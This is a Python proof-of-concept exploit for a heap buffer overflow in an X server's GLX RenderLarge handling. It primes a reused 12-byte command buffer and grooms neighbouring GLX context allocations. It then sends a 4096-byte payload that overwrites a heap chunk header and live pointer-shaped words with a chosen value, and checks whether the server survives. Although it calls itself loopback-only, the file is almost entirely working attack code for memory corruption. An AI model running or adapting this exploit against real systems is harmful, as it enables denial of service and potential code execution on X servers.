#!/usr/bin/env python3
"""Loopback-only probe: overflow a REUSED largeCmdBuf with live neighbours.

A complete 12-byte RenderLarge series resets largeCmdRequestsSoFar to 0 but
keeps largeCmdBuf/largeCmdBufSize (fn-vuln.inc:161-207), so the following
first request does NOT realloc. Wire requests between the two series can
therefore allocate live objects immediately after the 12-byte buffer before
the 4096-byte memcpy lands there. No target outside 127.0.0.1 is contacted.
"""
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import realwire


def render(c, opcode, tag, number, total, data):
    return realwire.glx.RenderLargeRequest(
        opcode=opcode, context_tag=tag, request_number=number,
        request_total=total, data_bytes=len(data), data=data).to_bytes("<")


def main():
    host, port, mode = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    value = int(sys.argv[4], 16) if len(sys.argv) > 4 else 0x4444444444444444
    c = realwire.Conn(host, port)
    opcode = c.query_extension("GLX")
    ctx_id = c.alloc_id()
    c.send(realwire.glx.CreateContextRequest(
        opcode=opcode, context_id=ctx_id, visual=c.root_visual, screen=0,
        share_list=0, is_direct=1).to_bytes("<"))
    pending = c.recv(0.4)
    if pending and pending[0] == 0:
        raise ConnectionError(f"CreateContext X11 error code={pending[1][1]}")
    raw = c.request(realwire.glx.MakeCurrentRequest(
        opcode=opcode, drawable=c.root_window, context_id=ctx_id).to_bytes("<"),
        "MakeCurrent")
    tag = struct.unpack_from("<I", raw, 8)[0]

    # Prime: a COMPLETE two-request series. The first request returns after
    # allocating the 12-byte buffer (fn-vuln.inc:118); only the second,
    # last request reaches ResetLargeCommandStatus (:207), which clears the
    # state but keeps largeCmdBuf/largeCmdBufSize allocated.
    prime = struct.pack("<II", 12, 1) + b"\x00" * 4
    c.send(render(c, opcode, tag, 1, 2, prime))
    c.send(render(c, opcode, tag, 2, 2, b""))
    time.sleep(0.3)
    pending = c.recv(0.3)
    print(f"PRIME_SENT bytes={len(prime)}+0 pending="
          f"{'none' if pending is None else f'type={pending[0]}'}", flush=True)

    # Grow live neighbours after the reused buffer, all loopback wire requests.
    for _ in range(8):
        c.send(realwire.glx.CreateContextRequest(
            opcode=opcode, context_id=c.alloc_id(), visual=c.root_visual,
            screen=0, share_list=0, is_direct=1).to_bytes("<"))
    c.request(realwire.x11.QueryExtensionRequest(name="GLX").to_bytes("<"),
              "post-prime liveness")
    print("NEIGHBOURS contexts=8 liveness=YES", flush=True)

    data = bytearray(struct.pack("<II", 12, 1) + b"\x44" * 4088)
    if mode == "chosen":
        data[24:32] = struct.pack("<Q", value)
    elif mode == "ptr":
        # Keep the adjacent 0x20 chunk header valid; replace six live
        # pointer-shaped words measured in the pristine pre-write dump.
        data[24:32] = struct.pack("<Q", 0x21)
        for off in (48, 64, 80, 120, 128, 136):
            data[off:off + 8] = struct.pack("<Q", value)
    shown = int.from_bytes(data[24:32], "little")
    c.send(render(c, opcode, tag, 1, 2, bytes(data)))
    print(f"ATTACK_MODE={mode} FIELD_VALUE=0x{shown:016x} "
          f"PTR_VALUE=0x{value:016x} dataBytes={len(data)} cmdlen=12 "
          f"tag=0x{tag:x}", flush=True)
    time.sleep(1.5)
    for k in range(8):
        try:
            c.send(realwire.glx.CreateContextRequest(
                opcode=opcode, context_id=c.alloc_id(), visual=c.root_visual,
                screen=0, share_list=0, is_direct=1).to_bytes("<"))
        except OSError as e:
            print(f"STRESS_SEND=NO iteration={k} ({e})", flush=True)
            break
    else:
        print("STRESS_SEND=YES contexts=8", flush=True)
    try:
        c.send(realwire.x11.QueryExtensionRequest(name="GLX").to_bytes("<"))
        r = c.recv()
        if r is not None and r[0] != 0:
            print("SERVER_ALIVE=YES", flush=True)
        else:
            code = r[1][1] if r is not None and r[0] == 0 else "-"
            print(f"SERVER_ALIVE=NO type={None if r is None else r[0]} "
                  f"code={code}", flush=True)
    except ConnectionError as e:
        print(f"SERVER_ALIVE=NO ({e})", flush=True)
    c.close()


if __name__ == "__main__":
    main()
